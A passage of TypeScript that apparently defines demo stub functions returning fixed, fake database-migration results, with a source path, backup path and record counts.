  migrated: false,
  marker: '',
  sources: [],
})

export const fakeMigrateImport = (path: string): MigrateImportResult => ({
  success: true,
  summary: {
    time: new Date().toISOString(),
    source: path || '/demo/old/database.db',
    backup: `${path || '/demo/old/database.db'}.bak-demo`,
    counts: { aspartames: 7, settings: 1, proxy_templates: 2 },
    scanned: { aspartames: 7, settings: 1, proxy_templates: 2 },
  },
})
